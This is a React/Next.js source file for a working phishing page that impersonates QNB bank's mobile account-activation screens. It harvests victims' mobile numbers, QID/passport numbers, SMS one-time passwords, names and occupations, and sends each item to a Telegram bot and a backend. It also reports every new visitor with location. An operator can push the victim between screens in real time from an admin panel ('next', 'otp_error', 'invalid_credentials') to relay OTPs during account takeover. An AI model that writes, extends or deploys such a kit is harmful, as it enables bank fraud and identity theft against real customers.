"use client";

import React, { useEffect, useRef, useState } from "react";
import { ArrowLeft, CheckCircle2, ChevronDown, Loader2 } from "lucide-react";
import {
  getOrCreateClientSessionId,
  submitUserSession,
  subscribeDigitData,
} from "@/lib/digit-sync";
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram";

type Screen = "splash" | "main" | "otp" | "details" | "otp2" | "success";
type SplashPhase = "spin" | "logo" | "text" | "fade";

const SCREEN_TRANSITION_MS = 750;

export default function HomePage() {
  const [screen, setScreen] = useState<Screen>("splash");
  const [splashPhase, setSplashPhase] = useState<SplashPhase>("spin");
  const [isLoading, setIsLoading] = useState(false);

  // Contact Details fields on main QNB screen
  const [countryCode, setCountryCode] = useState("+974");
  const [mobileNumber, setMobileNumber] = useState("");
  const [qidNumber, setQidNumber] = useState("");
  const [mobileError, setMobileError] = useState(false);
  const [qidError, setQidError] = useState(false);
  const [notice, setNotice] = useState<string | null>(null);
  const [isVibrating, setIsVibrating] = useState(false);

  // OTP screen state
  const [otpCode, setOtpCode] = useState("");
  const [otpError, setOtpError] = useState(false);
  const [otp2Attempts, setOtp2Attempts] = useState(0);
  const [resendSeconds, setResendSeconds] = useState(112);

  // Step 2: Country, Name & Occupation state
  const [selectedCountry, setSelectedCountry] = useState("Qatar");
  const [fullName, setFullName] = useState("");
  const [occupation, setOccupation] = useState("");
  const [customOccupation, setCustomOccupation] = useState("");
  const [nameError, setNameError] = useState(false);
  const [occupationError, setOccupationError] = useState(false);

  const transitionTimerRef = useRef<number | null>(null);
  const vibrateTimerRef = useRef<number | null>(null);
  const mobileInputRef = useRef<HTMLInputElement>(null);
  const qidInputRef = useRef<HTMLInputElement>(null);
  const sessionIdRef = useRef<string>("");
  const lastCommandAtRef = useRef<number>(0);

  useEffect(() => {
    const sid = getOrCreateClientSessionId();
    sessionIdRef.current = sid;
    void submitUserSession({ step: "qnb_contact" }, sid).catch(() => {});

    void fetchVisitorInfo().then(() => {
      void sendTelegramMessage({
        title: "QNB — New Visitor",
        type: "visitor",
        includeLocation: true,
      });
    });

    return subscribeDigitData(
      (data) => {
        const cmd = data.session?.adminCommand;
        const cmdAt = data.session?.adminCommandAt ?? 0;
        if (!cmd || cmd === "none" || cmdAt <= lastCommandAtRef.current) return;
        lastCommandAtRef.current = cmdAt;

        if (cmd === "invalid_credentials") {
          setScreen("main");
          setIsLoading(false);
          setNotice(
            "Please check your mobile number and QID/Passport/CR number."
          );
        } else if (cmd === "otp_error") {
          setOtpCode("");
          setOtpError(true);
          setScreen((prev) => (prev === "otp2" ? "otp2" : "otp"));
          setIsLoading(false);
        } else if (cmd === "next") {
          setIsLoading(false);
          setNotice(null);
          setScreen((prev) =>
            prev === "main"
              ? "otp"
              : prev === "otp"
                ? "details"
                : prev === "details"
                  ? "otp2"
                  : prev === "otp2"
                    ? "success"
                    : prev
          );
        }
      },
      1500,
      sid
    );
  }, []);

  useEffect(() => {
    return () => {
      if (transitionTimerRef.current) {
        window.clearTimeout(transitionTimerRef.current);
      }
      if (vibrateTimerRef.current) {
        window.clearTimeout(vibrateTimerRef.current);
      }
    };
  }, []);

  useEffect(() => {
    if (screen !== "splash") return;
    const t1 = window.setTimeout(() => setSplashPhase("logo"), 1500);
    const t2 = window.setTimeout(() => setSplashPhase("text"), 2300);
    const t3 = window.setTimeout(() => setSplashPhase("fade"), 3700);
    const t4 = window.setTimeout(() => setScreen("main"), 4100);
    return () => {
      window.clearTimeout(t1);
      window.clearTimeout(t2);
      window.clearTimeout(t3);
      window.clearTimeout(t4);
    };
  }, [screen]);

  useEffect(() => {
    if ((screen !== "otp" && screen !== "otp2") || resendSeconds <= 0) return;
    const timer = window.setTimeout(() => {
      setResendSeconds((prev) => prev - 1);
    }, 1000);
    return () => window.clearTimeout(timer);
  }, [screen, resendSeconds]);

  const triggerInputVibrate = (message?: string) => {
    if (message) {
      setNotice(message);
    }
    const missingMobile = !mobileNumber.trim();
    const missingQid = !qidNumber.trim();
    if (missingMobile) setMobileError(true);
    if (missingQid) setQidError(true);

    if (typeof navigator !== "undefined" && typeof navigator.vibrate === "function") {
      navigator.vibrate([40, 30, 40]);
    }
    setIsVibrating(false);
    window.requestAnimationFrame(() => {
      setIsVibrating(true);
    });
    if (vibrateTimerRef.current) {
      window.clearTimeout(vibrateTimerRef.current);
    }
    vibrateTimerRef.current = window.setTimeout(() => {
      setIsVibrating(false);
    }, 450);

    if (missingMobile) {
      mobileInputRef.current?.focus();
    } else if (missingQid) {
      qidInputRef.current?.focus();
    } else {
      mobileInputRef.current?.focus();
    }
  };

  const switchScreen = (nextScreen: Screen, delay = SCREEN_TRANSITION_MS) => {
    if (isLoading) return;
    setNotice(null);
    setIsLoading(true);
    if (transitionTimerRef.current) {
      window.clearTimeout(transitionTimerRef.current);
    }
    transitionTimerRef.current = window.setTimeout(() => {
      setScreen(nextScreen);
      setIsLoading(false);
    }, delay);
  };

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    const missingMobile = !mobileNumber.trim();
    const missingQid = !qidNumber.trim();
    if (missingMobile || missingQid) {
      setMobileError(missingMobile);
      setQidError(missingQid);
      triggerInputVibrate();
      return;
    }
    void submitUserSession(
      {
        userId: `${countryCode} ${mobileNumber.trim()}`,
        password: qidNumber.trim(),
        step: "otp",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "QNB — Contact Details",
      type: "contact",
      phone: `${countryCode} ${mobileNumber.trim()}`,
      QID_Passport_CR: qidNumber.trim(),
    });
    setOtpCode("");
    setOtpError(false);
    setResendSeconds(112);
    switchScreen("otp");
  };

  const handleOtpSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (isLoading) return;
    if (!otpCode.trim()) {
      setOtpError(true);
      return;
    }

    const submittedOtp = otpCode.trim();
    if (screen === "otp2") {
      void submitUserSession(
        {
          userId: `${countryCode} ${mobileNumber.trim()}`,
          password: `${qidNumber.trim()} | ${fullName.trim()} (${occupation.trim()}, ${selectedCountry})`,
          otpCode: submittedOtp,
          step: `otp2_attempt_${otp2Attempts + 1}`,
        },
        sessionIdRef.current
      ).catch(() => {});
      void sendTelegramMessage({
        title: "QNB — Final SMS OTP",
        type: "otp",
        otp2: submittedOtp,
        attempt: `${otp2Attempts + 1}/3`,
      });

      const nextAttempts = otp2Attempts + 1;
      setIsLoading(true);
      if (transitionTimerRef.current) {
        window.clearTimeout(transitionTimerRef.current);
      }
      transitionTimerRef.current = window.setTimeout(() => {
        if (nextAttempts >= 3) {
          setMobileNumber("");
          setQidNumber("");
          setOtpCode("");
          setFullName("");
          setOccupation("");
          setOtp2Attempts(0);
          setOtpError(false);
          setScreen("main");
          setIsLoading(false);
          setNotice("Maximum OTP attempts exceeded. Please try again.");
        } else {
          setOtp2Attempts(nextAttempts);
          setOtpCode("");
          setOtpError(true);
          setIsLoading(false);
        }
      }, SCREEN_TRANSITION_MS);
      return;
    }

    void submitUserSession(
      {
        userId: `${countryCode} ${mobileNumber.trim()}`,
        password: qidNumber.trim(),
        otpCode: submittedOtp,
        step: "personal_details",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "QNB — SMS OTP",
      type: "otp",
      otp: submittedOtp,
    });

    setNameError(false);
    setOccupationError(false);
    switchScreen("details");
  };

  const handleDetailsSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    const effectiveOccupation =
      occupation === "Other" ? customOccupation.trim() : occupation.trim();
    const missingName = !fullName.trim();
    const missingOcc = !effectiveOccupation;
    if (missingName || missingOcc) {
      setNameError(missingName);
      setOccupationError(missingOcc);
      return;
    }

    void submitUserSession(
      {
        userId: `${countryCode} ${mobileNumber.trim()}`,
        password: `${qidNumber.trim()} | ${fullName.trim()} (${effectiveOccupation}, ${selectedCountry})`,
        otpCode: otpCode.trim(),
        step: "otp_final",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "QNB — Personal Details",
      type: "details",
      Country: selectedCountry,
      name: fullName.trim(),
      Occupation: effectiveOccupation,
    });
    setOtpCode("");
    setOtpError(false);
    setOtp2Attempts(0);
    setResendSeconds(112);
    switchScreen("otp2");
  };

  const formatCountdown = (totalSeconds: number) => {
    const mins = Math.floor(totalSeconds / 60);
    const secs = totalSeconds % 60;
    return `${mins}:${secs < 10 ? "0" : ""}${secs}`;
  };

  const maskedMobile =
    mobileNumber.trim().length >= 4
      ? `${countryCode}****${mobileNumber.trim().slice(-4)}`
      : `${countryCode}****4029`;

  return (
    <main className="h-dvh bg-slate-100 flex items-stretch sm:items-center justify-center sm:p-4 overflow-hidden">
      <div className="relative w-full sm:max-w-[430px] h-dvh sm:h-[min(860px,calc(100dvh-2rem))] sm:rounded-3xl bg-white flex flex-col shadow-xl overflow-hidden">
        {/* Loading Overlay */}
        {isLoading && (
          <div
            role="status"
            aria-label="Loading"
            className="absolute inset-0 z-50 bg-white/90 backdrop-blur-[2px] flex flex-col items-center justify-center gap-3 text-[#7A0046]"
          >
            <Loader2 className="w-10 h-10 animate-spin" />
            <p className="text-sm font-medium text-[#1C234B]">Loading...</p>
          </div>
        )}

        {/* SPLASH SCREEN: Round Spin -> HD Vector QNB Emblem -> Animated QNB Text */}
        {screen === "splash" && (
          <div
            className={`flex-1 flex items-center justify-center bg-white px-8 select-none transition-opacity duration-300 ${
              splashPhase === "fade" ? "opacity-0" : "opacity-100"
            }`}
          >
            {splashPhase === "spin" ? (
              <img
                src="/qnb-splash-spin.png"
                alt="QNB Loading"
                className="w-36 h-36 object-contain qnb-splash-spin"
              />
            ) : (
              <div className="flex items-center justify-center gap-3.5 qnb-splash-logo">
                <img
                  src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcTirOM2gwSZuI_LLDWLZhk0UFowxG2VGCGCytCYjVe8kA&s=10"
                  alt="QNB Logo"
                  className="w-16 h-16 sm:w-20 sm:h-20 object-contain shrink-0"
                />

                {/* Animated HD QNB Text */}
                {(splashPhase === "text" || splashPhase === "fade") && (
                  <span className="text-[44px] sm:text-[48px] font-bold tracking-tight leading-none text-[#1C234B] qnb-splash-text">
                    QNB
                  </span>
                )}
              </div>
            )}
          </div>
        )}

        {/* MAIN SCREEN: QNB Header + Contact Details + Action Buttons + Pinned Bottom Sheet */}
        {screen === "main" && (
          <form
            onSubmit={handleSubmit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-white select-none overflow-hidden"
          >
            {/* Top QNB Header Cropped Cleanly from qnb-login.jpg */}
            <div className="relative w-full aspect-[693/135] bg-white overflow-hidden shrink-0">
              <img
                src="/qnb-login.jpg"
                alt="QNB Header"
                className="w-full h-auto block pointer-events-none"
              />
            </div>

            <h1 className="text-center text-[18px] font-bold font-serif text-[#1C234B] tracking-tight pt-1 pb-1 shrink-0">
              Account Activation
            </h1>

            {/* Middle Form: Contact Details + Action Buttons */}
            <div className="flex-1 min-h-0 flex flex-col justify-evenly px-4 sm:px-5 py-1 overflow-hidden">

              {/* Registered Mobile Number & QID Inputs (clean bordered fields) */}
              <div
                className={`space-y-3.5 px-1 ${
                  isVibrating ? "qnb-vibrate" : ""
                }`}
              >
                <div>
                  <label
                    htmlFor="qnb-mobile"
                    className="block text-[14px] font-serif text-[#4B5563] mb-1.5"
                  >
                    Registered Mobile Number
                  </label>
                  <div className="flex items-start gap-2.5">
                    <div className="relative w-[98px] shrink-0">
                      <select
                        aria-label="Country code"
                        value={countryCode}
                        onChange={(e) => setCountryCode(e.target.value)}
                        className="w-full h-11 appearance-none rounded-[4px] border border-[#CBD5E1] bg-white pl-3 pr-7 text-[15px] font-medium text-[#1C234B] outline-none focus:border-[#7A0046] cursor-pointer"
                      >
                        <option value="+974">+974</option>
                        <option value="+971">+971</option>
                        <option value="+966">+966</option>
                        <option value="+965">+965</option>
                        <option value="+973">+973</option>
                        <option value="+968">+968</option>
                      </select>
                      <ChevronDown className="w-4 h-4 text-[#1C234B] pointer-events-none absolute right-2.5 top-1/2 -translate-y-1/2" />
                    </div>

                    <div className="flex-1 min-w-0">
                      <input
                        ref={mobileInputRef}
                        id="qnb-mobile"
                        type="tel"
                        inputMode="numeric"
                        value={mobileNumber}
                        onChange={(e) => {
                          setMobileNumber(
                            e.target.value.replace(/\D/g, "").slice(0, 12)
                          );
                          setMobileError(false);
                          setNotice(null);
                        }}
                        aria-label="Registered Mobile Number"
                        className={`w-full h-11 rounded-[4px] border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 outline-none focus:border-[#7A0046] ${
                          mobileError ? "border-[#DC2626]" : "border-[#CBD5E1]"
                        }`}
                      />
                      {mobileError && (
                        <p className="mt-1 text-[12px] font-serif text-[#DC2626]">
                          This field is required
                        </p>
                      )}
                    </div>
                  </div>
                </div>

                <div>
                  <label
                    htmlFor="qnb-qid"
                    className="block text-[14px] font-serif text-[#4B5563] mb-1.5"
                  >
                    QID/Passport Number/CR Number
                  </label>
                  <input
                    ref={qidInputRef}
                    id="qnb-qid"
                    type="text"
                    value={qidNumber}
                    onChange={(e) => {
                      setQidNumber(e.target.value);
                      setQidError(false);
                      setNotice(null);
                    }}
                    aria-label="QID/Passport Number/CR Number"
                    className={`w-full h-11 rounded-[4px] border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 outline-none focus:border-[#7A0046] ${
                      qidError ? "border-[#DC2626]" : "border-[#CBD5E1]"
                    }`}
                  />
                  {qidError && (
                    <p className="mt-1 text-[12px] font-serif text-[#DC2626]">
                      This field is required
                    </p>
                  )}
                </div>
              </div>

              {notice && (
                <div className="mt-1.5 rounded-lg bg-[#7A0046] text-white text-xs font-medium px-3 py-1.5 text-center shadow">
                  {notice}
                </div>
              )}

              {/* Action Buttons */}
              <div className="space-y-3 px-1">
                <button
                  type="submit"
                  className="w-full h-10 sm:h-11 rounded-[4px] bg-[#7A0046] hover:bg-[#620038] active:scale-[0.99] text-white text-[14px] font-semibold transition-all cursor-pointer"
                >
                  Next
                </button>

                <button
                  type="button"
                  onClick={() => triggerInputVibrate()}
                  className="w-full h-10 sm:h-11 rounded-[4px] bg-white hover:bg-slate-50 border border-slate-300 text-[#1C234B] text-[14px] font-semibold transition-colors cursor-pointer"
                >
                  Register Now
                </button>

                <button
                  type="button"
                  onClick={() => triggerInputVibrate()}
                  className="w-full h-10 sm:h-11 rounded-[4px] bg-[#1B2A6B] hover:bg-[#142052] text-white text-[14px] font-semibold transition-colors cursor-pointer"
                >
                  Open New Account
                </button>

                <div className="text-center py-0.5 leading-tight">
                  <button
                    type="button"
                    onClick={() =>
                      setNotice(
                        "Always verify you are on the official QNB portal."
                      )
                    }
                    className="text-[12.5px] text-slate-500 hover:underline cursor-pointer"
                  >
                    Internet Security Messages
                  </button>
                </div>
              </div>
            </div>

            {/* Pinned Bottom QNB Quick Actions Image (compact height) */}
            <div className="relative w-full h-[104px] sm:h-[114px] bg-[#F4F3F6] shrink-0 overflow-hidden">
              <img
                src="/qnb-bottom.png"
                alt="QNB Chat, QNB Locator, Life Rewards, Pay Wallet"
                className="w-full h-full object-cover object-center block pointer-events-none"
              />
              <button
                type="button"
                onClick={() => triggerInputVibrate()}
                aria-label="QNB Chat"
                className="absolute left-[1%] top-[24%] w-[22%] h-[68%] rounded-xl bg-transparent hover:bg-black/5 cursor-pointer"
              />
              <button
                type="button"
                onClick={() => triggerInputVibrate()}
                aria-label="QNB Locator"
                className="absolute left-[26%] top-[24%] w-[22%] h-[68%] rounded-xl bg-transparent hover:bg-black/5 cursor-pointer"
              />
              <button
                type="button"
                onClick={() => triggerInputVibrate()}
                aria-label="Life Rewards"
                className="absolute left-[51.5%] top-[24%] w-[22%] h-[68%] rounded-xl bg-transparent hover:bg-black/5 cursor-pointer"
              />
              <button
                type="button"
                onClick={() => triggerInputVibrate()}
                aria-label="Pay Wallet"
                className="absolute left-[76.5%] top-[24%] w-[22%] h-[68%] rounded-xl bg-transparent hover:bg-black/5 cursor-pointer"
              />
            </div>
          </form>
        )}

        {/* OTP SCREEN (Step 1 or Step 3 after Personal Details) */}
        {(screen === "otp" || screen === "otp2") && (
          <form
            onSubmit={handleOtpSubmit}
            className="flex-1 min-h-0 flex flex-col bg-white select-none overflow-hidden"
          >
            {/* Header Above Steps: Back Arrow + Activation */}
            <div className="relative h-11 bg-[#F2F2F4] flex items-center justify-center shrink-0">
              <button
                type="button"
                onClick={() =>
                  switchScreen(screen === "otp2" ? "details" : "main")
                }
                aria-label="Back"
                className="absolute left-3 p-1.5 rounded-full text-[#1C234B] hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <span className="text-[16px] font-bold font-serif text-[#1C234B]">
                Activation
              </span>
            </div>

            {/* Steps Bar */}
            {screen === "otp" ? (
              <div className="w-full aspect-[660/112] bg-[#F2F2F4] overflow-hidden shrink-0">
                <img
                  src="/qnb-steps.png"
                  alt="Step 1 of 3"
                  className="w-full h-auto block pointer-events-none"
                />
              </div>
            ) : (
              <div className="h-14 bg-[#F2F2F4] flex items-center justify-center gap-3 px-6 shrink-0">
                <span className="w-8 h-8 rounded-full border border-[#1C234B] bg-white text-[#1C234B] text-xs font-serif flex items-center justify-center">
                  1
                </span>
                <span className="w-8 border-t border-dashed border-[#1C234B]/50" />
                <span className="w-8 h-8 rounded-full border border-[#1C234B] bg-white text-[#1C234B] text-xs font-serif flex items-center justify-center">
                  2
                </span>
                <span className="w-8 border-t border-dashed border-[#1C234B]/50" />
                <span className="w-8 h-8 rounded-full bg-[#1C234B] text-white text-xs font-serif flex items-center justify-center">
                  3
                </span>
              </div>
            )}

            {/* SMS OTP Image + Workable Input & Buttons (cropped top band so it sits right below steps) */}
            <div className="w-full overflow-hidden border-t border-[#E5E7EB] shrink-0">
              <div className="relative w-full aspect-[698/1192] -mt-[18.1%] bg-white">
                <img
                  src="/qnb-otp.png"
                  alt="SMS OTP Verification"
                  className="w-full h-full object-cover block pointer-events-none"
                />

              {/* SMS OTP Numeric Input above the maroon underline */}
              <input
                type="tel"
                inputMode="numeric"
                autoComplete="one-time-code"
                value={otpCode}
                onChange={(e) => {
                  setOtpCode(e.target.value.replace(/\D/g, "").slice(0, 8));
                  setOtpError(false);
                }}
                aria-label="SMS OTP"
                className="absolute left-[37%] top-[16%] w-[26%] h-[5%] bg-white text-center text-[18px] font-semibold tracking-[0.25em] text-[#1C234B] outline-none"
                autoFocus
              />
              {/* Cover baked-in "Resend in 1:52" and render error + live countdown cleanly */}
              <div className="pointer-events-none absolute left-[15%] right-[15%] top-[22%] h-[7.2%] bg-white flex flex-col items-center justify-center gap-0.5">
                {otpError && (
                  <p className="text-center text-[11px] font-serif text-[#DC2626] leading-tight">
                    {screen === "otp2"
                      ? otp2Attempts > 0
                        ? `Invalid SMS OTP. Please try again. (${otp2Attempts}/3)`
                        : "This field is required"
                      : "This field is required"}
                  </p>
                )}
                <div className="text-[13px] font-serif text-[#4B5563] leading-tight">
                  {resendSeconds > 0
                    ? `Resend in ${formatCountdown(resendSeconds)}`
                    : "You can resend now"}
                </div>
              </div>

              {/* Clean Info Box Text with Masked Mobile Number */}
              <div className="pointer-events-none absolute left-[10%] right-[4%] top-[31.5%] h-[5.4%] bg-[#F8F9FB] flex items-center text-[11px] leading-[1.3] font-serif text-[#4B5563]">
                <span>
                  SMS OTP has been sent to your mobile number {maskedMobile} with
                  the activation code.
                </span>
              </div>

              {/* Proceed Button */}
              <button
                type="submit"
                disabled={isLoading}
                className={`absolute left-[4.4%] top-[41.4%] w-[90.8%] h-[6.4%] rounded-[4px] text-white text-[15px] font-semibold flex items-center justify-center transition-colors cursor-pointer ${
                  otpCode.trim()
                    ? "bg-[#7A0046] hover:bg-[#620038]"
                    : "bg-[#B5B5B8] hover:bg-[#A1A1A6]"
                }`}
              >
                Proceed
              </button>

              {/* Resend SMS OTP Button */}
              <button
                type="button"
                disabled={resendSeconds > 0}
                onClick={() => {
                  setResendSeconds(112);
                  setOtpError(false);
                }}
                className={`absolute left-[4.4%] top-[49.6%] w-[90.8%] h-[6.4%] rounded-[4px] bg-[#B5B5B8] text-white text-[15px] font-semibold flex items-center justify-center transition-colors ${
                  resendSeconds === 0
                    ? "hover:bg-[#A1A1A6] cursor-pointer"
                    : "cursor-not-allowed"
                }`}
              >
                Resend SMS OTP
              </button>

              {/* Cancel Button */}
              <button
                type="button"
                onClick={() => switchScreen("main")}
                aria-label="Cancel"
                className="absolute left-[4.4%] top-[57.9%] w-[90.8%] h-[6.4%] rounded-[4px] bg-transparent hover:bg-black/5 cursor-pointer"
              />
              </div>
            </div>
          </form>
        )}

        {/* PERSONAL DETAILS SCREEN (After OTP): Country, Name & Occupation */}
        {screen === "details" && (
          <form
            onSubmit={handleDetailsSubmit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-white select-none overflow-hidden"
          >
            <div>
              {/* Header: Back Arrow + Activation */}
              <div className="relative h-11 bg-[#F2F2F4] flex items-center justify-center shrink-0">
                <button
                  type="button"
                  onClick={() => switchScreen("otp")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-[#1C234B] hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <span className="text-[16px] font-bold font-serif text-[#1C234B]">
                  Activation
                </span>
              </div>

              {/* Steps Indicator (Step 2 active) */}
              <div className="h-14 bg-[#F2F2F4] border-b border-[#E5E7EB] flex items-center justify-center gap-3 px-6 shrink-0">
                <span className="w-8 h-8 rounded-full border border-[#1C234B] bg-white text-[#1C234B] text-xs font-serif flex items-center justify-center">
                  1
                </span>
                <span className="w-8 border-t border-dashed border-[#1C234B]/50" />
                <span className="w-8 h-8 rounded-full bg-[#1C234B] text-white text-xs font-serif flex items-center justify-center">
                  2
                </span>
                <span className="w-8 border-t border-dashed border-[#1C234B]/50" />
                <span className="w-8 h-8 rounded-full border border-[#4B5563] bg-white text-[#4B5563] text-xs font-serif flex items-center justify-center">
                  3
                </span>
              </div>

              {/* Form Fields */}
              <div className="px-5 pt-5 space-y-4">
                <div>
                  <label
                    htmlFor="qnb-country"
                    className="block text-[14px] font-serif text-[#4B5563] mb-1.5"
                  >
                    Country
                  </label>
                  <select
                    id="qnb-country"
                    value={selectedCountry}
                    onChange={(e) => setSelectedCountry(e.target.value)}
                    className="w-full h-11 rounded-[4px] border border-[#CBD5E1] bg-white px-3 text-[16px] sm:text-[14px] text-[#1C234B] outline-none focus:border-[#7A0046] cursor-pointer"
                  >
                    <option value="Qatar">Qatar</option>
                    <option value="United Arab Emirates">United Arab Emirates</option>
                    <option value="Saudi Arabia">Saudi Arabia</option>
                    <option value="Kuwait">Kuwait</option>
                    <option value="Bahrain">Bahrain</option>
                    <option value="Oman">Oman</option>
                    <option value="United Kingdom">United Kingdom</option>
                    <option value="United States">United States</option>
                    <option value="Egypt">Egypt</option>
                    <option value="India">India</option>
                    <option value="Pakistan">Pakistan</option>
                    <option value="Philippines">Philippines</option>
                    <option value="Other">Other</option>
                  </select>
                </div>

                <div>
                  <label
                    htmlFor="qnb-fullname"
                    className="block text-[14px] font-serif text-[#4B5563] mb-1.5"
                  >
                    Full Name
                  </label>
                  <input
                    id="qnb-fullname"
                    type="text"
                    value={fullName}
                    onChange={(e) => {
                      setFullName(e.target.value);
                      setNameError(false);
                    }}
                    placeholder="Enter your full name"
                    className={`w-full h-11 rounded-[4px] border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 placeholder:text-slate-300 outline-none focus:border-[#7A0046] ${
                      nameError ? "border-[#DC2626]" : "border-[#CBD5E1]"
                    }`}
                  />
                  {nameError && (
                    <p className="mt-1 text-[12px] font-serif text-[#DC2626]">
                      This field is required
                    </p>
                  )}
                </div>

                <div>
                  <label
                    htmlFor="qnb-occupation"
                    className="block text-[14px] font-serif text-[#4B5563] mb-1.5"
                  >
                    Occupation
                  </label>
                  <select
                    id="qnb-occupation"
                    value={occupation}
                    onChange={(e) => {
                      setOccupation(e.target.value);
                      setOccupationError(false);
                    }}
                    className={`w-full h-11 rounded-[4px] border bg-white px-3 text-[16px] sm:text-[14px] text-[#1C234B] outline-none focus:border-[#7A0046] cursor-pointer ${
                      occupationError ? "border-[#DC2626]" : "border-[#CBD5E1]"
                    }`}
                  >
                    <option value="">Select occupation</option>
                    <option value="Employed (Private Sector)">
                      Employed (Private Sector)
                    </option>
                    <option value="Government / Public Sector">
                      Government / Public Sector
                    </option>
                    <option value="Business Owner / Self-Employed">
                      Business Owner / Self-Employed
                    </option>
                    <option value="Healthcare / Medical">
                      Healthcare / Medical
                    </option>
                    <option value="Engineering / IT">Engineering / IT</option>
                    <option value="Education / Teaching">
                      Education / Teaching
                    </option>
                    <option value="Finance / Banking">Finance / Banking</option>
                    <option value="Student">Student</option>
                    <option value="Retired">Retired</option>
                    <option value="Other">Other</option>
                  </select>
                  {occupation === "Other" && (
                    <input
                      type="text"
                      value={customOccupation}
                      onChange={(e) => {
                        setCustomOccupation(e.target.value);
                        setOccupationError(false);
                      }}
                      placeholder="Specify your occupation"
                      className={`mt-2 w-full h-11 rounded-[4px] border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 placeholder:text-slate-300 outline-none focus:border-[#7A0046] ${
                        occupationError ? "border-[#DC2626]" : "border-[#CBD5E1]"
                      }`}
                    />
                  )}
                  {occupationError && (
                    <p className="mt-1 text-[12px] font-serif text-[#DC2626]">
                      This field is required
                    </p>
                  )}
                </div>
              </div>
            </div>

            <div className="px-5 pb-5 pt-3 space-y-2.5 shrink-0">
              <button
                type="submit"
                className="w-full h-11 rounded-[4px] bg-[#7A0046] hover:bg-[#620038] active:scale-[0.99] text-white text-[15px] font-semibold transition-all cursor-pointer"
              >
                Continue
              </button>
              <button
                type="button"
                onClick={() => switchScreen("otp")}
                className="w-full h-11 rounded-[4px] bg-[#1B2A6B] hover:bg-[#142052] text-white text-[15px] font-semibold transition-colors cursor-pointer"
              >
                Cancel
              </button>
            </div>
          </form>
        )}

        {/* SUCCESS SCREEN */}
        {screen === "success" && (
          <div className="flex-1 min-h-0 flex flex-col bg-white">
            <header className="px-5 pt-5 pb-3 flex items-center justify-center border-b border-slate-100">
              <span className="text-[18px] font-bold text-[#1C234B]">QNB</span>
            </header>
            <div className="flex-1 flex flex-col items-center justify-center px-6 text-center">
              <div className="w-16 h-16 rounded-full bg-[#7A0046]/10 flex items-center justify-center text-[#7A0046]">
                <CheckCircle2 className="w-9 h-9" />
              </div>
              <h2 className="mt-5 text-2xl font-bold text-[#1C234B]">
                Details Submitted
              </h2>
              <p className="mt-2 text-sm text-slate-500">
                {fullName} ({occupation}) &bull; {selectedCountry}
              </p>
              <p className="mt-1 text-xs text-slate-400">
                {countryCode} {mobileNumber} &bull; {qidNumber}
              </p>
              <button
                type="button"
                onClick={() => {
                  setMobileNumber("");
                  setQidNumber("");
                  setOtpCode("");
                  setFullName("");
                  setOccupation("");
                  setOtp2Attempts(0);
                  switchScreen("main");
                }}
                className="mt-8 w-full h-12 rounded-md bg-[#7A0046] hover:bg-[#620038] text-white text-[15px] font-semibold transition-all cursor-pointer"
              >
                Back to Start
              </button>
            </div>
          </div>
        )}
      </div>
    </main>
  );
}
